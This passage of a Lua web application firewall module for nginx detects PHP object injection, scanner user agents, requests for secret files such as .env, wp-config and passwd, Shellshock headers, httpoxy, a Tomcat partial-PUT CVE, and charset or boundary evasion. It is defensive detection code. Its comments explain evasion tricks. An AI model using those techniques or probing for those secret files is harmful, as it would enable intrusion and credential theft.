    local dec = ngx.decode_base64(v)
    if dec and _has_serialized_gadget(dec) then return true end
  end
  return false
end

function _M.is_joomla_autoupdate_request(uri, args, body, headers)
  local a = args or ""
  if not has(a, "jautoupdate") then return false end
  if (uri or ""):sub(-10) ~= "/index.php" then return false end
  local b = body or ""
  headers = headers or {}
  local raw_cl = headers["content-length"] or headers["Content-Length"]
  if type(raw_cl) == "table" then return false end   -- nginx 400s this anyway
  local cl = tonumber(header_string(raw_cl))
  if b ~= "" or (cl and cl > 0) then
    -- The WAF reads a capped prefix of the body: a value cut short could hide a
    -- class past the cap, so only a body seen WHOLE qualifies — and only a form
    -- body, which is what PHP parses into $_POST and all this parser reads.
    if cl ~= #b then return false end
    local ct = lower(header_string(headers["content-type"] or headers["Content-Type"]))
    if not has(ct, "application/x-www-form-urlencoded") then return false end
  end
  local query, form = _form_pairs(a, {}), _form_pairs(b, {})
  local routed = false
  for _, kv in ipairs(query) do
    -- Joomla routes on $_GET only; PHP keeps the last duplicate.
    if kv[1] == "jautoupdate" then routed = (kv[2] ~= "" and kv[2] ~= "0") end
  end
  if not routed then return false end
  -- Exactly one copy of each parameter across query and body: extract.php's
  -- requests never repeat one, so there is no "which copy does PHP use" to get
  -- wrong. A key PHP would rewrite (a NUL, a leading space, `.`, `[`) is not
  -- an exact allowlisted name, so it disqualifies the request too.
  local seen, has_task = {}, false
  for _, list in ipairs({ query, form }) do
    for _, kv in ipairs(list) do
      local k, v = kv[1], kv[2]
      if not JOOMLA_AUTOUPDATE_PARAMS[k] or seen[k] then return false end
      seen[k] = true
      if k == "instance" then
        -- Canonical base64 only (padding at the very end), so what we decode is
        -- what PHP decodes: nginx's decoder stops at the first `=`, while PHP's
        -- non-strict base64_decode() skips it and carries on — `b64(clean)=b64(gadget)`
        -- would show us only the clean half. PHP also skips whitespace and any
        -- stray byte; those fail this match instead of being decoded differently.
        if #v % 4 ~= 0 or not v:match("^[%w%+/]*=?=?$") then return false end
        local dec = ngx.decode_base64(v)
        if not dec or not _serialized_objects_only(dec, JOOMLA_EXTRACT_CLASSES) then return false end
      elseif k == "task" then
        -- Exact-matched to extract.php's three verbs; no room for a payload.
        if not JOOMLA_AUTOUPDATE_TASKS[v] then return false end
        has_task = true
      else
        -- password / jautoupdate: must carry no serialized gadget, raw or
        -- base64'd (a WordPress plugin that unserialize()s the param is the
        -- threat; ZIPExtraction doesn't exist there).
        if _param_carries_object(v) then return false end
      end
    end
  end
  return has_task
end

-- [R2] Unauthenticated PHP object injection (deserialization -> RCE). Closes the
-- 153-site object-injection exposure (kirki/jet-engine/woodmart/
-- better-search-replace/fusion …) WITHOUT a per-plugin endpoint list: a PHP
-- serialized OBJECT marker in an UNAUTHENTICATED request is near-zero FP, because
-- legit serialized blobs (WooCommerce/Elementor/WPML) ride AUTHENTICATED
-- admin-ajax and carry the WP logged-in cookie. Stronger than rule 306
-- (WAF_SERIALIZE, challenge, ARGS-ONLY): scans args AND body, and decodes base64
-- object blobs (closing rule 304's logonly B64_OBJ_INJECT gap). Emits WAF_RCE
-- (already armed) at block.
--
-- The AUTHENTICATED case is deliberately left to rule 306 at `challenge` — an
-- exploit tool can't solve the JS challenge, and a real admin passing a legit
-- serialized blob is only challenged, never blocked/banned.
--
-- The Akeeba Restore endpoints (see _is_akeeba_restore_endpoint) are excluded at
-- the call site: they legitimately transport a base64 serialized object every step.
--
-- `nab` is the shared, memoized normalized+lowercased args+body (get_norm_ab()),
-- so this rule adds NO extra normalization pass. The UNAUTH gate lives at the
-- call site (so an authenticated request skips even nab materialisation). `args`
-- and `body` are the RAW surfaces, used only for the case-sensitive base64 scan.
function _M.detect_php_object_injection(nab, args, body)
  if nab and nab ~= "" and _has_php_object_marker(nab) then return "PLAIN" end
  -- base64'd object: a base64 PHP object starts "O:"->Tzo / "C:"->Qzo (base64 is
  -- case-sensitive). Cheap prefix prefilter on the raw surfaces before building
  -- the scan string; only decode candidates with that exact prefix, then confirm
  -- the decoded bytes carry the object marker.
  local ra, rb = args or "", body or ""
  if has(ra, "Tzo") or has(rb, "Tzo") or has(ra, "Qzo") or has(rb, "Qzo") then
    for cand in (ra .. "&" .. rb):gmatch("[TQ]zo[A-Za-z0-9+/]+=*") do
      if #cand >= 12 then
        local dec = ngx.decode_base64(cand)
        if dec and _has_php_object_marker(lower(dec)) then return "BASE64" end
      end
    end
  end
  return nil
end

-- WP All Import's own file upload, which rule 333 lets through: a POST to
-- wp-admin/admin.php?page=pmxi-admin-settings&action=upload whose PHP object
-- stands inside an uploaded file and nowhere else. The file is a shop's product
-- export (a CSV / XML with serialized meta in its cells), sent by the plugin's
-- import screen; WordPress checks the login and the nonce before the plugin
-- sees it. 333 refused it (FP 2026-12-21, docs/waf.md FP case 16).
-- Kept narrow, since the edge cannot check the login: the exact script, in the
-- document root or one directory below it (a front controller that routes on
-- path segments, Magento's, needs more of them in front to reach an upload
-- controller; no dot in the directory, so no index.php/ either), one `page` and
-- one `action`, and an object in the query, a field or a file NAME still hits.
do  -- the block keeps the file under Lua's 200 locals
local PMXI_WANT = { page = true, action = true }
function _M.is_wp_all_import_upload(uri, method, args, body, headers)
  if lower(method or "") ~= "post" or not has(args or "", "pmxi-admin-settings") then return false end
  local u = uri or ""
  if u ~= "/wp-admin/admin.php" and not u:find("^/[%w_%-]+/wp%-admin/admin%.php$") then return false end
  local f = _M.php_request_fields("get", args, "", headers, PMXI_WANT)
  if not (f.page and #f.page == 1 and f.page[1] == "pmxi-admin-settings"
          and f.action and #f.action == 1 and f.action[1] == "upload") then return false end
  local ct = php_content_type(headers)
  if not body or php_media_type(ct) ~= "multipart/form-data" then return false end
  local rest, from = {}, 1
  for _, p in ipairs(php_file_parts(body, ct)) do
    if p[2] and p[3] and p[2] >= from then
      rest[#rest + 1] = body:sub(from, p[2] - 1)
      from = p[3] + 1
    end
  end
  if from == 1 then return false end  -- no file: nothing here is the plugin's upload
  rest[#rest + 1] = body:sub(from)
  local outside = table.concat(rest, "\n")
  return _M.detect_php_object_injection(normalize(args .. "&" .. outside), args, outside) == nil
end
end

-- ─────────────────────────────────────────────────────────────────────────────
-- RESEARCH ADDITIONS – HEADER / PROTOCOL CHECKS
-- ─────────────────────────────────────────────────────────────────────────────

-- [top-6a] Bad UA scorer.
-- Sources: uusec scanner-detection (plugin), anti_ddos_challenge.lua UA list.
--
-- Returns: score (int), composite_tag (string) or 0, nil if nothing fires.
--
-- Two tiers:
--   INSTANT  - known scanner tool UAs fire regardless of score.
--              These have zero legitimate use on shared hosting.
--   SCORED   - weak signals that are innocent alone but suspicious in combination.
--              Each signal adds points; caller checks against CFG.bad_ua_min_score.
--
-- Scored signals and weights:
--   UA presence:  empty/whitespace=+2, generic HTTP lib=+2
--   Method:       HEAD=+1   (scanners probe existence cheaply)
--   Headers:      no Accept=+1, no Referer on non-root URI=+1
--   URI target:   sensitive file (.env/.git/wp-config)=+4,
--                 credential/backup artifact (*.sql, passwords.txt)=+3
--   The URI and header signals count only once the UA scored (empty or a
--   script library): a browser UA returns 0 before them. A secret file
--   asked for with any UA is rule 104's (detect_secret_file_path).
function _M.detect_bad_ua_scored(headers, uri, method, args)
  headers = headers or {}
  local ua  = header_string(headers["user-agent"] or headers["User-Agent"])
  local ual = lower(ua)

  -- INSTANT: named scanner / exploit tools - bypass scoring
  -- Slowloris self-identifies via Referer
  local ref = lower(headers["referer"] or headers["Referer"] or "")
  if has(ref, "code.google.com/p/slowhttptest") then return 99, "REF_SLOWLORIS" end

  if has(ual, "sqlmap")    then return 99, "UA_SQLMAP" end
  if has(ual, "nikto")     then return 99, "UA_NIKTO" end
  if has(ual, "nessus")    then return 99, "UA_NESSUS" end
  if has(ual, "masscan")   then return 99, "UA_MASSCAN" end
  if has(ual, "zgrab")     then return 99, "UA_ZGRAB" end
  if has(ual, "nuclei")    then return 99, "UA_NUCLEI" end
  if has(ual, "dirbuster") then return 99, "UA_DIRBUSTER" end
  if has(ual, "gobuster")  then return 99, "UA_GOBUSTER" end
  if has(ual, "wfuzz")     then return 99, "UA_WFUZZ" end
  if has(ual, "awvs")      then return 99, "UA_AWVS" end
  if has(ual, "appscan")   then return 99, "UA_APPSCAN" end

  -- Fake / impossible legacy browser families seen in bot traffic.
  -- Start as challenge via rule_bad_ua = "challenge".
  if ual:match("msie%s+[1-8]%.") and not ual:match("trident/[5-9]%.") then
    return 99, "UA_FAKE_LEGACY_MSIE"
  end

  if has(ual, "windows 95")
     or has(ual, "windows 98")
     or has(ual, "win 9x 4.90")
     or has(ual, "windows ce") then
    return 99, "UA_FAKE_LEGACY_WINDOWS"
  end

  if ual:match("trident/[1-4]%.") then
    return 99, "UA_FAKE_LEGACY_TRIDENT"
  end

  -- SCORED: accumulate weak signals
  local score = 0
  local tags  = {}
  local ul = lower(uri or "")
  local m = lower(method or "")

  -- Signal 1: UA quality (+2 for empty or known generic lib)
  if ua == "" or ual:match("^%s*$") then
    score = score + 2; tags[#tags+1] = "UA_EMPTY"
  elseif has(ual, "python-requests") then
    score = score + 2; tags[#tags+1] = "UA_PY_REQUESTS"
  elseif has(ual, "libwww-perl") then
    score = score + 2; tags[#tags+1] = "UA_LIBWWW"
  elseif has(ual, "winhttp") then
    score = score + 2; tags[#tags+1] = "UA_WINHTTP"
  elseif has(ual, "httrack") then
    score = score + 2; tags[#tags+1] = "UA_HTTRACK"
  end

  -- If UA is perfectly fine, no further scoring needed.
  -- machine_style (40+ has() calls) and ref are only needed when UA is suspicious,
  -- so defer them to after this early-exit to avoid wasting CPU on normal requests.
  if score == 0 then return 0, nil end

  local machine_style = is_machine_style_endpoint(ul) or is_front_controller_machine_query(ul, args)

  -- A JSON body (POST / PUT / PATCH; application/json or a `+json` suffix
  -- type) sent to a NAMED vhost is machine-style too. A browser form never
  -- posts JSON without script, and a page's script sends Accept and Referer;
  -- what posts JSON with neither is a server: a payment gateway's or bank's
  -- webhook whose receiver the site names itself (TBI Bank's
  -- `/tbi_status_update_<n>.php`, 2026-12-04, qualityweb), which no path list
  -- keeps up with. A 14-day read of all 8 edge nodes (2026-12-04): every
  -- score-4 hit of this shape (69) was such a webhook; the attacks at the same
  -- score were form posts (comment spam), XML (xmlrpc, EWS) or JSON to a
  -- BARE-IP Host (router / camera exploits on /cgi-bin/webapi), so an
  -- IP-literal or missing Host does not qualify. Only the two header
  -- penalties go: the empty-UA +2 and the URI targets below still score.
  if not machine_style and (m == "post" or m == "put" or m == "patch") then
    local mt = lower(header_string(headers["content-type"] or headers["Content-Type"])):match("^%s*([^;%s]+)") or ""
    if mt == "application/json" or mt:match("^application/[%w%.%-]+%+json$") then
      -- Any IP spelling stays unrelaxed: a trailing-dot IPv4 (`1.2.3.4.`)
      -- and an IPv6 literal with an embedded IPv4 (`::ffff:1.2.3.4`), which
      -- the util's literal checks (hex and colons only) do not read as IPs.
      local h = strip_host_port(header_string(headers["host"] or headers["Host"])):gsub("%.$", "")
      machine_style = h ~= "" and not is_ipv4_literal(h)
                      and not (h:find(":", 1, true) and h:match("^[%x:%.]+$"))
    end
  end
  local ref = lower(headers["referer"] or headers["Referer"] or "")

  -- Signal 2: HEAD method (+1) - cheap existence probe used by scanners
  if m == "head" then
    score = score + 1; tags[#tags+1] = "HEAD"
  end

  -- Pre-compute URI risk class used by header-quality scoring.
  local uri_sensitive = false
  local uri_backup = false

  if has(ul, "/.git/")             then uri_sensitive = true end
  if has(ul, "/.env")              then uri_sensitive = true end
  if has(ul, "/wp-config.php")     then uri_sensitive = true end
  if has(ul, "/.htaccess")         then uri_sensitive = true end
  if has(ul, "/.htpasswd")         then uri_sensitive = true end
  if has(ul, "/config.php")        then uri_sensitive = true end
  if has(ul, "/configuration.php") then uri_sensitive = true end
  if has(ul, "/settings.php")      then uri_sensitive = true end

  -- Exclude ordinary password/account/reset routes from credential-artifact scoring.
  local is_normal_password_route = false
  if has(ul, "/my-account/lost-password") then is_normal_password_route = true end
  if has(ul, "/lost-password")            then is_normal_password_route = true end
  if has(ul, "/reset-password")           then is_normal_password_route = true end
  if has(ul, "/wp-login.php?action=lostpassword") then is_normal_password_route = true end

  local cred_artifact = false

  if ul:match("%.sql$") or ul:match("%.sql%.gz$") or ul:match("%.sql%.zip$") then
    uri_backup = true
  end

  -- Match filename/artifact style targets, not every app route containing "password".
  if not is_normal_password_route then
    if ul == "passwd" or has(ul, "/passwd") then
      cred_artifact = true
    end
    if ul:match("passwords?%.txt$") or has(ul, "/passwords.txt") or has(ul, "/password.txt") then
      cred_artifact = true
    end
    if ul:match("credentials?%.txt$") or has(ul, "/credential.txt") or has(ul, "/credentials.txt") then
      cred_artifact = true
    end
    if ul:match("credentials?%.json$") or has(ul, "/credential.json") or has(ul, "/credentials.json") then
      cred_artifact = true
    end
    if ul:match("secrets?%.env$") or has(ul, "/secret.env") or has(ul, "/secrets.env") then
      cred_artifact = true
    end
  end


  if cred_artifact then
    uri_backup = true
  end
  local in_backup_path = has(ul, "/backup") or has(ul, "/bak/") or has(ul, "/old/")
                      or has(ul, "/restore") or has(ul, "/archive")
  if in_backup_path and (ul:match("%.zip$") or ul:match("%.tar$") or ul:match("%.gz$")
                      or ul:match("%.rar$") or ul:match("%.tgz$")) then
    uri_backup = true
  end

  local strict_header_scoring = (m ~= "get" and m ~= "head") or uri_sensitive or uri_backup

  -- Signal 3: no Accept header (+1)
  -- Applied only on higher-risk request context to avoid FP on benign crawlers.
  -- Suppress for machine-style endpoints where browser header expectations do not apply.
  local accept = header_string(headers["accept"] or headers["Accept"])
  if accept == "" and strict_header_scoring and not machine_style then
    score = score + 1; tags[#tags+1] = "NO_ACCEPT"
  end

  -- Signal 4: no Referer on a non-trivial URI (+1)
  -- Skip scoring on root, common entry points, and static assets
  -- Suppress for machine-style endpoints where Referer is often absent by design.
  local is_entry = (ul == "/" or ul == ""
    or ul:match("%.map$")
    or ul:match("%.json$")
    or ul:match("%.xml$")
    or ul:match("%.css$") or ul:match("%.js$")  or ul:match("%.ico$")
    or ul:match("%.png$") or ul:match("%.jpg$") or ul:match("%.gif$")
    or ul:match("%.svg$") or ul:match("%.woff"))
  if strict_header_scoring and not machine_style and not is_entry and ref == "" then
    score = score + 1; tags[#tags+1] = "NO_REFERER"
  end

  -- Signal 5: URI targets a high-value sensitive file (+4)
  if uri_sensitive then
    if has(ul, "/.git/")             then tags[#tags+1] = "URI_GIT" end
    if has(ul, "/.env")              then tags[#tags+1] = "URI_ENV" end
    if has(ul, "/wp-config.php")     then tags[#tags+1] = "URI_WPCONFIG" end
    if has(ul, "/.htaccess")         then tags[#tags+1] = "URI_HTACCESS" end
    if has(ul, "/.htpasswd")         then tags[#tags+1] = "URI_HTPASSWD" end
    if has(ul, "/config.php")        then tags[#tags+1] = "URI_CONFIG_PHP" end
    if has(ul, "/configuration.php") then tags[#tags+1] = "URI_JOOMLA_CFG" end
    if has(ul, "/settings.php")      then tags[#tags+1] = "URI_SETTINGS_PHP" end
    score = score + 4
  end

  -- Signal 6: URI targets a credential / backup artifact (+3)
  -- Archives only scored when inside a backup-like path to avoid
  -- flagging legitimate CDN or media ZIP downloads.
  if uri_backup then
    if ul:match("%.sql$") or ul:match("%.sql%.gz$") or ul:match("%.sql%.zip$") then
      tags[#tags+1] = "URI_SQL_DUMP"
    end
    if cred_artifact then
      tags[#tags+1] = "URI_CRED_FILE"
    end
    if in_backup_path and (ul:match("%.zip$") or ul:match("%.tar$") or ul:match("%.gz$")
                        or ul:match("%.rar$") or ul:match("%.tgz$")) then
      tags[#tags+1] = "URI_BACKUP_ARCHIVE"
    end
    score = score + 3
  end

  return score, table.concat(tags, "+")
end

-- Rule 202: a User-Agent whose first byte is a double quote. A form-spam tool
-- seen on every edge node (2026-11-26: ~7.3k requests in about a day of logs, ~93% from Tor
-- exits, the rest from VPN / datacenter ranges) sends its UA wrapped in
-- literal quotes ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) ...
-- Chrome/142..." and an iPhone iOS 18.3.2 one; nginx logs them as \x22). It
-- fills Contact Form 7, comment, WooCommerce / OpenCart / WHMCS registration
-- and ticket forms, so the site mails its text to third parties. No browser
-- sends a quote there: a quoted config value pasted into a headless tool does.
-- The tool can drop the quotes, so this is a cheap tell, not a defence.
function _M.detect_quoted_ua(headers)
  headers = headers or {}
  local ua = header_string(headers["user-agent"] or headers["User-Agent"])
  if ua:byte(1) == 34 then return "QUOTED" end
  return nil
end

-- [top-6b] Shellshock CVE-2014-6271 / CVE-2014-7169.
-- Source: uusec shellshock-vulnerability.lua.
-- Pattern: () { in any header value (CGI exposes headers as env vars).
-- The URI/path branch was removed after a 2026-05-08 production analysis
-- found the only URI hit was a JS code fragment "/function(t){...}" — JS
-- minifiers commonly produce "() {" in URL paths and that is not Shellshock.
-- Real Shellshock exploits arrive via CGI headers (User-Agent, Cookie,
-- Referer); the URI surface produced FPs without catching real attacks.
function _M.detect_shellshock(headers, _uri)
  local pat = "%(%)%s*{"

  headers = headers or {}
  for hname, hval in pairs(headers) do
    if type(hval) == "string" then
      -- Plain precheck before the allocating url_decode_once() call.
      -- Shellshock is "() {"; URL-encoded form starts with %28%29.
      -- Nearly all headers pass neither, so the decode is almost never reached.
      if hval:find("() {", 1, true) or hval:find("%28%29", 1, true) then
        local decoded = url_decode_once(hval)
        if decoded:find(pat) then
          return "SHELLSHOCK_HDR:" .. tostring(hname):sub(1, 32)
        end
      end
    end
  end

  return nil
end

-- [top-6c] Header presence vulnerability checks.
-- Sources: uusec header-vulnerability.lua + cve-2025-24813.lua.
--   * Proxy:     – httpoxy: CGI/FastCGI sees HTTP_PROXY env var, can redirect outbound traffic.
--   * PUT /…/session + Content-Range – CVE-2025-24813: Tomcat partial PUT RCE (March 2025).
-- No browser or WebDAV client sends `Proxy:`. The Tomcat check keys on method
-- + path + header, so it only fires for a partial PUT to a file named `session`.
--
-- `If:` / `Lock-Token:` (HEADER_IF_WEBDAV / HEADER_LOCK_TOKEN, CVE-2017-7269)
-- were REMOVED 2026-09-29. Both are ordinary RFC 4918 WebDAV headers: every
-- Nextcloud / ownCloud / Office / OS WebDAV client sends them on DELETE, PUT,
-- MOVE and UNLOCK, and a sync client cannot solve a challenge. The CVE is an
-- IIS 6.0 overflow, and no node runs IIS. Over 150 h the fleet's only hits
-- were one Nextcloud client's deletes (docs/waf.md FP case 12). Don't
-- re-add a presence check; a signature for that CVE would need its public PoC
-- (CLAUDE.md: never write a CVE signature from memory) and a target to guard.
function _M.detect_header_vulns(headers, uri, method)
  headers = headers or {}

  if headers["proxy"] or headers["Proxy"] then
    return "HEADER_HTTPOXY"
  end

  -- CVE-2025-24813: PUT request to a path ending in /session with Content-Range
  if lower(method or "") == "put" then
    local u = lower(uri or "")
    if u:match("/session$")
       and (headers["content-range"] or headers["Content-Range"]) then
      return "CVE_2025_24813"
    end
  end

  return nil
end

-- ─────────────────────────────────────────────────────────────────────────────
-- RESEARCH ADDITIONS – CONTENT-TYPE / PROTOCOL ANOMALY CHECKS
-- ─────────────────────────────────────────────────────────────────────────────

-- [top-7] Content-Type header anomaly detection.
-- Sources: uusec abnormal-character-encoding-requests.lua +
--          uusec boundary-exception-interception.lua.
--
-- Charset bypass: attackers set Content-Type: application/x-www-form-urlencoded;
--   charset=IBM037 (or IBM500, cp875 etc.) so the WAF can't decode the payload
--   while the backend still processes it using its own charset logic.
--   Only allow the small set of charsets that nginx/PHP legitimately uses.
--
-- Boundary bypass: PHP's non-RFC-compliant multipart boundary parsing can be
--   exploited by sending a malformed boundary= value to confuse content scanners.

-- Content-Type charset allowlist for detect_content_type_anomaly.
--
-- Threat: a charset the WAF cannot decode but the backend can (EBCDIC/IBM037,
-- UTF-7, UTF-16) lets an exploit's metacharacters (< > ' " ( ) ;) be smuggled
-- past the raw-byte scan and reconstituted server-side. A charset is SAFE here
-- iff it is an ASCII SUPERSET — the 0x00-0x7F range, which holds every exploit
-- metacharacter, maps to ASCII unchanged — so the WAF and the backend see the
-- same bytes and no evasion is possible. That covers UTF-8, every ISO-8859-*
-- and Windows-125x NATIONAL charset (incl. Greek `iso-8859-7`/`windows-1253`,
-- Cyrillic, Hebrew, Arabic, Turkish, Baltic, Vietnamese), KOI8, TIS-620, and
-- the ASCII-compatible CJK multibyte encodings. It excludes EBCDIC
-- (IBM0xx/cp5xx/cp875/cp1026 — a wholly different byte map), UTF-7 (`+ADw-`=`<`)
-- and UTF-16/UTF-32 (NUL-interleaved) — the real evasion vectors — which stay
-- flagged, as do unknown charsets (fail-safe allowlist).
--
-- Before this list only Latin + Chinese were allowed, so a legitimate Greek (or
-- any non-Latin) form/API POST declaring its charset was challenged (rule 604).
local CHARSET_SAFE = {
  ["utf-8"]=true, ["utf8"]=true, ["us-ascii"]=true, ["ascii"]=true,
  -- CJK multibyte (ASCII-compatible low range)
  ["gbk"]=true, ["gb2312"]=true, ["gb-2312"]=true, ["gb18030"]=true,
  ["big5"]=true, ["big5-hkscs"]=true,
  ["shift_jis"]=true, ["shift-jis"]=true, ["sjis"]=true, ["x-sjis"]=true,
  ["cp932"]=true, ["ms932"]=true, ["windows-31j"]=true,
  ["euc-jp"]=true, ["eucjp"]=true, ["euc-kr"]=true, ["euckr"]=true,
  ["ks_c_5601-1987"]=true, ["ksc5601"]=true, ["ksc_5601"]=true,
  ["windows-936"]=true, ["windows-949"]=true, ["windows-950"]=true,
  -- Thai / Cyrillic / national-charset aliases
  ["tis-620"]=true, ["windows-874"]=true, ["cp874"]=true,
  ["koi8-r"]=true, ["koi8-u"]=true,
  ["latin1"]=true, ["latin-1"]=true, ["latin2"]=true, ["latin5"]=true,
  ["greek"]=true, ["iso-ir-126"]=true, ["ecma-118"]=true,
  ["cyrillic"]=true, ["hebrew"]=true, ["arabic"]=true,
}

local function charset_is_safe(cs)
  if CHARSET_SAFE[cs] then return true end
  -- ISO-8859-N single-byte national charsets (Latin-1..Latin-10, Greek=7,
  -- Cyrillic=5, Hebrew=8, Arabic=6, Turkish=9, Baltic=13, ...) — all ASCII
  -- supersets. `iso8859-7` (no dash) and `iso-8859-7` both accepted.
  if cs:match("^iso%-?8859%-%d%d?$") then return true end
  -- Windows-125x (and the `cp125x` alias): 1250 Central-Euro, 1251 Cyrillic,
  -- 1252 Western, 1253 GREEK, 1254 Turkish, 1255 Hebrew, 1256 Arabic,
  -- 1257 Baltic, 1258 Vietnamese. NOT cp5xx/cp0xx/cp875/cp1026 (EBCDIC).
  if cs:match("^windows%-125%d$") then return true end
  if cs:match("^cp125%d$") then return true end
  return false
end

function _M.detect_content_type_anomaly(headers)
  headers = headers or {}
  local ct = headers["content-type"] or headers["Content-Type"] or ""
  if ct == "" then return nil end

  -- Non-string Content-Type indicates header injection
  if type(ct) ~= "string" then return "CT_NON_STRING" end

  local ctl = lower(ct)

  if has(ctl, "charset") then
    -- Accept a quoted value too (RFC 2045 quoted-string) so a dangerous charset
    -- can't dodge the check by quoting: `charset="ibm037"`. `_` is allowed so
    -- `shift_jis`/`ks_c_5601-1987` capture whole.
    local charset_val = ctl:match('charset%s*=%s*"([^"]+)"')
                     or ctl:match("charset%s*=%s*([%w%-_]+)")
    if charset_val and not charset_is_safe(charset_val) then
      return "CT_CHARSET_BYPASS:" .. charset_val:sub(1, 32)
    end
    -- Multiple charset= declarations in one Content-Type
    local _, n = ctl:gsub("charset", "charset")
    if n > 1 then return "CT_MULTI_CHARSET" end
  end

  if has(ctl, "boundary") then
    -- Count boundary= *declarations*, not bare substring occurrences.
    -- Browser-generated boundary strings (e.g. ----WebKitFormBoundaryXxx,
    -- ---------------------------1234567890) contain the word "boundary"
    -- inside the value itself, so counting the raw word gives n=2 on every
    -- normal file upload.  Counting "boundary=" is safe and correct.
    local _, n = ctl:gsub("boundary%s*=", "boundary=")
    if n > 1 then return "CT_MULTI_BOUNDARY" end
    -- Boundary value: allow leading dashes (RFC 2046 permits up to 70 chars
    -- of printable ASCII; browsers use long dash prefixes by convention).
    local bval = ctl:match("boundary%s*=%s*([^%s;,]+)")
    -- RFC 2045 allows the parameter value to be a quoted-string. cPanel
    -- webmail (and other server-internal multipart producers) emit
    -- `boundary="----WebKitFormBoundary..."` with literal surrounding
    -- quotes. Strip them before validating. (A coarser read than
    -- php_mp_boundary, which rules 412 and the field reader use: it only
    -- feeds this anomaly check.)
    if bval then
      bval = bval:gsub('^"', ''):gsub('"$', '')
    end
    -- Validate against RFC 2046 `bcharsnospace` — the exact legal boundary
    -- alphabet: DIGIT / ALPHA / ' ( ) + _ , - . / : = ?. (`,` is in the class
    -- for completeness but never actually reaches here: the extraction above,
    -- `[^%s;,]+`, truncates at any comma — `,` doubles as a Content-Type param
    -- separator — so the effective accepted set is bcharsnospace minus `,`.)
    -- The old class allowed
    -- only [A-Za-z0-9._-], so legit server-to-server MIME producers that use the
    -- RFC-legal `=` / `+` / `/` / `:` were flagged (audit F15): JavaMail
    -- (`----=_Part_0_…`), Python email (`===============…==`), SOAP/Axis. Those
    -- are non-browser clients that cannot solve a JS challenge, so rule 604 broke
    -- the POST outright. Chars OUTSIDE bcharsnospace (space, control bytes, `<`
    -- `>` `;` `"` `@` `$` `%` backtick …) — the ones that actually desync a
    -- WAF-vs-PHP multipart split — are still rejected, so the anti-evasion value
    -- is preserved; this only stops rejecting RFC-legal boundaries.
    if bval and bval ~= "" and not bval:match("^[0-9A-Za-z'()+_,./:=?%-]+$") then
      return "CT_BAD_BOUNDARY"
    end
  end

  return nil
end

-- Rule 613: more than one Content-Type line. ngx.req.get_headers() returns a
-- table only for a repeated header, so equal lines and an empty one count too.
function _M.detect_content_type_repeated(headers)
  local ct = headers and (headers["content-type"] or headers["Content-Type"])
  return type(ct) == "table" and #ct > 1
end

-- ua_is_declared_crawler: true when the UA self-identifies as a known crawler /
-- link-preview / AI bot. These legitimately ship sparse headers (no Sec-Fetch,
-- often no Accept-Language) yet also carry a `Chrome/` token for render-compat,
-- so they would trip the fetch-metadata tell below. They are a SEPARATE, known
-- category — kept out of that shadow measurement so it reflects browser-CLAIMING
-- automation, not honest bots. This is logonly hygiene, NOT a security boundary:
-- verified-bot exemption for any future ENFORCEMENT is the challenge/PTR layer's
-- job (a UA token is spoofable, so it must never gate an adverse action). The set
-- is a curated in-code constant of tokens that never appear in a real browser UA.
-- Named crawlers only — tokens that never appear in a REAL browser UA and that
-- unambiguously identify a specific known crawler / link-preview / AI bot. The
-- bare generic "bot" is deliberately NOT here: it collides with real device names
-- (e.g. CUBOT phones) and hands an attacker a one-token skip, while the named set
-- below already covers the crawlers we want to keep out of the measurement. The
-- generic "crawler"/"spider" ARE kept (no real browser or device carries them). An
-- unlisted "…bot" that isn't one of these is treated like any other header-poor
-- browser-claimer — measuring it in the logonly shadow is fine.
local CRAWLER_UA_TOKENS = {
  "googlebot", "bingbot", "slurp", "duckduckbot", "baiduspider", "yandex",
  "applebot", "petalbot", "bytespider", "facebookexternalhit", "facebot",
  "twitterbot", "linkedinbot", "pinterest", "telegrambot", "whatsapp",
  "discordbot", "redditbot", "embedly", "quora link preview",
  "ahrefsbot", "semrushbot", "mj12bot", "dotbot", "dataforseobot",
  "gptbot", "oai-searchbot", "chatgpt-user", "claudebot", "anthropic-ai",
  "claude-web", "ccbot", "google-extended", "perplexitybot", "amazonbot",
  "meta-externalagent", "crawler", "spider",
  -- Monitoring / SEO / product-search bots that carry a `Chrome/` token yet
  -- self-declare (so they would otherwise trip the fetch-metadata tell): named
  -- here, evasion-resistant. Add more by name as burn-in surfaces them —
  -- deliberately NOT a generic escape token (a bare "+http"/"bot" match would
  -- hand an attacker a one-token skip of the shadow, the same reason bare "bot"
  -- is excluded above).
  "sleepbot",
  -- GeedoShopProductFinder (geedo.com price/product search; PTR
  -- product-search-*.geedo.com): "(KHTML, like Gecko; GeedoShopProductFinder)
  -- Chrome/142…" — an honest, self-declared crawler that was ~2/3 of the 612
  -- shadow fleet-wide (2026-09-05: 10 208 of 15 349 hits/48 h on one host).
  -- Keeping it OUT of the measurement is hygiene only; whether Geedo may crawl
  -- a shop is a traffic-rule decision (the `block_geedo` recipe), not this
  -- rule's.
  "geedoshopproductfinder",
  -- 612 hygiene (2026-09-23): ad-ecosystem / security / search crawlers that
  -- carry a `Chrome/` token yet self-declare, and a site's own cache warmer.
  -- Named, evasion-resistant (a bare token would hand an attacker a skip).
  --   bitsightbot     — BitSight security-ratings crawler
  --   iaskbot         — iAsk.ai search crawler
  --   aranet-searchbot— Aranet search crawler
  --   wp rocket       — WP Rocket's preload fetcher (the site warming its own cache)
  "bitsightbot", "iaskbot", "aranet-searchbot", "wp rocket",
  -- 612 hygiene (2026-10-06, 7-day read on seven nodes): two more that
  -- self-declare yet carry a `Chrome/` token.
  --   wp-rocket — WP Rocket's SaaS fetcher ("compatible; WP-Rocket-SaaS/1.0";
  --               One.com, `?nowprocket=1` URLs): the hyphenated spelling the
  --               "wp rocket" token above never matched
  --   smtbot    — SimilarTech's crawler ("compatible; SMTBot/1.0")
  -- WordPress.com's mShots screenshot service was left OUT on purpose: its UA is
  -- a literal HeadlessChrome, the automation this tell measures, so a name skip
  -- would let any headless stack drop out by appending "WP.com mShots".
  "wp-rocket", "smtbot",
}
-- IN_APP_UA_TOKENS: in-app WebViews (social apps, ad SDKs) — a real person
-- tapping a link or an ad inside the app. These are genuine Chromium WebViews (they carry
-- the `Chrome/NNN` token) but the embedding app's network stack ships a page
-- navigation with neither Sec-Fetch-* nor Accept-Language, so they satisfy the
-- tell exactly like headless automation while being the opposite of it.
-- Observed 2026-09-05 (GR residential, product and article pages): TikTok's
-- in-app browser ("… Mobile Safari/537.36 musical_ly_46.7.3 … AppName/musical_ly
-- …"). Add others (Facebook/Instagram in-app, Android `; wv)` WebViews) by name
-- only once burn-in shows them firing — a plain Android WebView sends both
